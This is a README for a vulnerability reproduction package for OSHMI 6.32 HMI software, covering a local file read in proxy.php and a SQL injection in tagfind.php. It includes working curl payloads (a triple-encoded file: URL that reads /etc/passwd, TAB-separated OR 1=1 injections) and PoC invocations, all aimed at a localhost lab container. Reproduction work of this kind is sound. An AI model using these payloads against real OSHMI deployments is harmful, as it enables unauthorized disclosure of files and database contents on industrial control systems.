# OSHMI 6.32 —— 复现镜像 + CVE-2026-160558 / CVE-2026-160559 复现交付

本目录是交付根目录：一个 OSHMI **V6.32**（原版 `htdocs/proxy.php`、`htdocs/tagfind.php` 逐字节未改）的
单容器漏洞复现镜像（`role=repro`），以及种子 CVE-2026-160558 与扩展候选 CVE-2026-160559 的 PoC、
抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、瘦身审计、CVE 条目、nonce、PCAP 绑定）
- 复现报告：`REPORT-CVE-2026-160558.md`、`REPORT-CVE-2026-160559.md`
- PoC：`poc/cve-2026-160558.py`、`poc/cve-2026-160559.py`
- 证据：`evidence/CVE-2026-160558.pcap`、`evidence/CVE-2026-160559.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展检索候选文档：`docs/CVE-2026-160558-nvd-candidates.md`

## 漏洞一句话

1. **CVE-2026-160558**（CWE-180，CVSS 7.5 HIGH，种子）：OSHMI ≤ 6.32 的 `htdocs/proxy.php` 先做
   `urldecode` 后的 `stripos($url,"file:")===0` 检查（47 行），但 `get_fcontent()` 里（8 行）**又**
   `urldecode()` 一次后才把 URL 交给 `curl`。未认证攻击者用三重 percent-encode 的 `file:` URL
   （raw query `URL=file%25253A%25252F%25252F%25252Fetc%25252Fpasswd`，公告称 double-encoded payload）
   让检查时字符串仍是 `file%3A...`、检查通过，随后解码成 `file:///etc/passwd` 传给 `curl`
   （未设 `CURLOPT_PROTOCOLS`，libcurl 允许 `file` 协议），把 web 服务器可读的本地文件原文回显给
   未认证客户端（`Access-Control-Allow-Origin: *`）。
2. **CVE-2026-160559**（SQL 注入，CVSS 5.3，扩展候选，`discovered_from=CVE-2026-160558`）：`htdocs/tagfind.php`
   把 `$_GET["q"]` 直接拼进 `dumpdb.sl3` 的 SQL 查询；只把空格 `str_replace(' ','%')`，用 **TAB**
   当 SQL 空白即可绕过。未认证 `q='\tOR\t(1=1)\tOR\t'` 让被 `i.estalm!=3` 过滤的 `HIDDEN-01` 行返回，
   并可用布尔盲注（`unicode(substr(ANOTACAO,i,1))>mid`）逐字符读出 `dumpdb.ANOTACAO` 列
   （`NPONTO=4` 的 lab 金丝雀值 `OSHMI_DB_2f91c4`，15 字符）。

## 镜像

- 交付镜像 tag：`oshmi:6.32-w038`
- digest：`sha256:4d8aff0f5df68f19c7341b2f7abf270cbea826cc4648e09f6e97bffab3082c62`
- 大小：83,524,493 字节（瘦身前 naive baseline 452,623,850 → 最终 83,524,493；
  `profile=repro-rebuild`，methods：`php74-apache-to-php74-cli-alpine-base`、
  `php-builtin-server-instead-of-apache-mod-php`、
  `ship-original-proxy.php-and-tagfind.php-only-no-frontend-assets`、`no-extra-package-install`、
  `single-purpose-nonroot-user`、`numeric-chown-copy`）
- 来源/构成：
  - 底座 `php:7.4-cli-alpine`（官方 PHP **7.4.33**，内置 `curl`（libcurl 支持 `file://`）、`mbstring`、`pdo_sqlite`）；
  - `COPY` 原版 OSHMI V6.32 `htdocs/proxy.php`（sha256
    `bda55cfd58485adaa48e961b7487b6c651dbb9837bd7bf12a2aace44d872baef`）与 `htdocs/tagfind.php`
    （sha256 `a052af5fd7495b8d9e736212a4c9149778d15daa7e263258c3ef0233325c3e36`）到 `/var/www/html/`；
  - `COPY` 实验用 `/var/www/db/dumpdb.sl3`：按 OSHMI 原版 `db/db_cold/create_dumpdb.sql` 建表 + 4 行 lab 数据；
  - 最小化：不包含 OSHMI 其余前端资源/驱动/后端；以 PHP 内置 web 服务器替代 Apache/mod_php 承载同一份原版 PHP 文件。
  - 构建材料与源码比对归档在兄弟目录 `../oshmi_6.32_build/`（非交付物，`clean-delivery.sh` 移出）。

## 容器内服务与配置

| 项 | 值 |
|---|---|
| 端口 | `8080/tcp` —— PHP 内置 web 服务器，`-t /var/www/html`（`/proxy.php`、`/tagfind.php` 为原版） |
| 容器内回环 `127.0.0.1:9090` | PHP 内置静态页服务（`/opt/canary-baseline/plain.txt`），仅作 `http://` 正向对照靶，不对外暴露 |
| 启动命令 | `/usr/local/bin/start-oshmi.sh`（`cd /var/www/html`，先后台起 9090 对照服务，再 `exec php -S 0.0.0.0:8080 -t /var/www/html`） |
| 数据库 | `/var/www/db/dumpdb.sl3`（`tagfind.php` 用 `sqlite:../db/dumpdb.sl3`）：表 `dumpdb`（OSHMI 原版 schema）+ 4 行 lab 数据 |
| 运行用户 | `oshmi`（uid/gid 1001，非 root） |
| 认证 | 无（两个端点均不检查任何认证；两个漏洞未认证即可利用） |
| 实验夹具 | `/opt/oshmi-private/canary.txt`（webroot 外金丝雀，含 `OSHMI_W038_PRIVATE_CANARY_9c4e21`）；`/opt/canary-baseline/plain.txt`（`OSHMI_PROXY_HTTP_BASELINE_OK`）；`dumpdb` 行：`PUMP-01`/`PUMP-02`/`VALVE-01`（ESTALM=0，正常列出）与 `HIDDEN-01`（ESTALM=3，正常不列出；`ANOTACAO=OSHMI_DB_2f91c4`） |

## 导入镜像

```bash
# tar 位于交付目录之外的外部目录（本机为 /home/wsl/chat/docker_tar/）；校验和以 MANIFEST.json 的
# image.tar_sha256 / image.tar_bytes 为准（无伴生 .sha256 文件）
cd /home/wsl/chat/docker_tar
sha256sum *.tar   # 对照 MANIFEST.json 的 image.tar_sha256 / tar_bytes
docker load -i <匹配到 tar_sha256 的 tar 文件>
docker images --format '{{.Repository}}:{{.Tag}}' | grep -E '^oshmi:6\.32-w038$'
```

## 启动

```bash
# 宿主端口只绑 127.0.0.1；不要加 --privileged/--cap-add/--device/--network host，也不要挂载 docker.sock
docker run -d --name oshmi-w038 -p 127.0.0.1::8080 oshmi:6.32-w038
PORT=$(docker port oshmi-w038 8080/tcp | head -1 | sed 's/.*://')
```

就绪约 1 秒：

```bash
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' "http://127.0.0.1:$PORT/proxy.php"   # 200（空 body）
curl -s --noproxy '*' "http://127.0.0.1:$PORT/tagfind.php?q=PUMP" | grep -o "PUMP-0[0-9]"     # PUMP-01 / PUMP-02
```

### 手工复现

```bash
# CVE-2026-160558 —— 对照：webroot 外文件直接访问 404；单/双重编码 file: 被拦截（200 空 body）
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' "http://127.0.0.1:$PORT/opt/oshmi-private/canary.txt"        # 404
curl -s --noproxy '*' "http://127.0.0.1:$PORT/proxy.php?URL=file%3A%2F%2F%2Fetc%2Fpasswd" | wc -c                  # 0
curl -s --noproxy '*' "http://127.0.0.1:$PORT/proxy.php?URL=file%253A%252F%252F%252Fetc%2Fpasswd" | wc -c           # 0
# CVE-2026-160558 —— 触发：三重编码 file: URL 读取本地文件
curl -s --noproxy '*' "http://127.0.0.1:$PORT/proxy.php?URL=file%25253A%25252F%25252F%25252Fetc%252Fpasswd" | head -2
curl -s --noproxy '*' "http://127.0.0.1:$PORT/proxy.php?URL=file%25253A%25252F%25252F%25252Fopt%252Foshmi-private%252Fcanary.txt"

# CVE-2026-160559 —— 对照：正常查询不含 HIDDEN-01；数字开头被 die()
curl -s --noproxy '*' "http://127.0.0.1:$PORT/tagfind.php?q=PUMP" | grep -c "HIDDEN-01"                            # 0
# CVE-2026-160559 —— 触发：TAB 作为 SQL 空白注入（%09）；(1=1) 返回 HIDDEN-01，(1=2) 不返回
curl -s --noproxy '*' "http://127.0.0.1:$PORT/tagfind.php?q=%27%09OR%09%281%3D1%29%09OR%09%27" | grep -c "HIDDEN-01" # 1
curl -s --noproxy '*' "http://127.0.0.1:$PORT/tagfind.php?q=%27%09OR%09%281%3D2%29%09OR%09%27" | grep -c "HIDDEN-01" # 0
```

### 复现验证（PoC + 抓包 + 门禁）

```bash
# PoC 自带对照与触发（末行 REPRO_VERDICT: ...）；CVE-2026-160559 PoC 会做 106 个请求（布尔盲注提取）
REPRO_NONCE=RV-demo-160558 python3 poc/cve-2026-160558.py --target "http://127.0.0.1:$PORT"
REPRO_NONCE=RV-demo-160559 python3 poc/cve-2026-160559.py --target "http://127.0.0.1:$PORT"

# 完整门禁（同 nonce 复跑核对已归档 PCAP，回写 MANIFEST）：
bash /home/wsl/yixuan_skills/vul/kit/scripts/repro-verify.sh poc/cve-2026-160558.py \
    --target "http://127.0.0.1:$PORT" --cve CVE-2026-160558 \
    --nonce RV-bcecbcfebc3b7dbc8fd2a787 --update-manifest --project .
bash /home/wsl/yixuan_skills/vul/kit/scripts/repro-verify.sh poc/cve-2026-160559.py \
    --target "http://127.0.0.1:$PORT" --cve CVE-2026-160559 \
    --nonce RV-a8529f933c351b64f0efcbdf --update-manifest --project .
```

或重新抓包：`--capture-port` 一体抓包在连续短请求下可能漏抓尾部（dumpcap 缓冲块未刷出），建议按各报告
§4 手工 `capture-pcap.sh start` → 跑 PoC → 等 2~2.5 秒 → `stop` → `archive`，再用 `--nonce` 跑验证器。

## 已知现象（预期行为，不是镜像坏了）

- `GET /proxy.php` 无 `URL` 参数返回 HTTP 200、空 body（`error_reporting(0)`）。
- 单重/双重编码 `file:` 与不存在的文件返回 HTTP 200 但 `Content-Length: 0`（47 行 `die()` 或 curl 读不到）。
- `GET /tagfind.php?q=1` 返回 200、仅 `<html><body>`（16 字节）—— 被 `(int)$q` 守卫 `die()`。
- `q=ZZZNOEXIST` 返回 200、约 41 字节空页（无 `<option`）。
- PHP 8.x 下原版 `proxy.php:14` 的 4 参数 `curl_setopt` 会致命错误（HTTP 500）；本镜像固定为 PHP 7.4.33
  （OSHMI 支持的 PHP 7 运行时）。
- `tagfind.php` 没有屏蔽 warning，注入 SQL 出错时响应里会出现 PHP Warning（不是镜像坏了）。
- 容器内 9090 端口只在容器回环监听，宿主不可达；不要把它当成对外服务。

## 边界（这个环境不展示什么）

- 不含 OSHMI 其余前端/驱动/数据库服务；只有原版 `proxy.php`、`tagfind.php` 与实验用 `dumpdb.sl3`。真实部署的
  Apache/Nginx + PHP 栈未在本镜像内复测。
- `dumpdb.sl3` 是 lab 数据（按 OSHMI 原版建表脚本建表 + 4 行），不是现场测点数据。
- 不含修复版本对照（OSHMI V6.32 与 master HEAD 两个文件逐字节相同，目前无公开修复 release）。
- 未测 `proxy.php` 的 `TYPE` 参数、重定向跟随（301/302）分支、`javascript_loop` 递归分支；未测 `tagfind.php`
  的 `*`/`?` 通配符分支与 `inp` 参数；`http://` 正向对照仅用容器内回环服务。

## 安全声明

- 本镜像是未认证 LFI + SQL 注入漏洞的复现环境，**严禁暴露公网或不可信网络**。
- 运行示例只把端口发布到 `127.0.0.1`；`-P` 会发布到宿主所有接口 —— 不要用 `-P` 跑长期实验。
- 不要给容器 `--privileged`、`--cap-add`、`--device`，不要挂载 `docker.sock` 或宿主敏感路径。
- 实验结束后 `docker rm -f oshmi-w038` 清理自己的容器。

## 交付文件清单

- `MANIFEST.json` —— 交付契约（镜像 digest/tar 绑定/瘦身审计/两条 CVE 的 nonce、PCAP 绑定）
- `REPORT-CVE-2026-160558.md`、`REPORT-CVE-2026-160559.md` —— 复现报告（源码定位、解码链路/SQL 构造、PCAP 摘要、对照、边界）
- `poc/cve-2026-160558.py`、`poc/cve-2026-160559.py` —— 独立 PoC（末行 `REPRO_VERDICT: ...`）
- `evidence/CVE-2026-160558.pcap`、`evidence/CVE-2026-160559.pcap` —— 抓包证据
- `evidence/SHA256SUMS`、`evidence/MAP.tsv` —— 证据校验与抓包溯源
- `docs/CVE-2026-160558-nvd-candidates.md` —— 扩展检索候选文档与复现结果

## 复现状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-160558 | PASS | 72 | evidence/CVE-2026-160558.pcap | poc/cve-2026-160558.py | REPORT-CVE-2026-160558.md | triple-encoded file: URL bypasses proxy.php:47 stripos(file:) gate after proxy.php:46 urldecode() and reaches curl after proxy.php:8 urldecode(): /etc/passwd returned 200 len=1290 starting 'root:x:0:0:'; canary /opt/oshmi-private/canary.txt (outside webroot, direct GET 404) returned 200 len=133 containing OSHMI_W038_PRIVATE_CANARY_9c4e21; controls: single/double-encoded file: and nonexistent file all returned 0-byte 200, http:// baseline via proxy returned 28-byte OSHMI_PROXY_HTTP_BASELINE_OK body |
| CVE-2026-160559 | PASS | 1396 | evidence/CVE-2026-160559.pcap | poc/cve-2026-160559.py | REPORT-CVE-2026-160559.md | unauthenticated tagfind.php?q= SQLi (TAB whitespace bypasses str_replace(' ','%')): payload "' OR (1=1) OR '" returns ESTALM=3 row HIDDEN-01 that normal q=PUMP never lists; control (1=2) excludes it; boolean-based blind oracle (substr/unicode predicates) read dumpdb.ANOTACAO of NPONTO=4 = OSHMI_DB_2f91c4 (15 chars, 106 requests total); column is not selected by tagfind.php |

总计 2 条：PASS=2 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
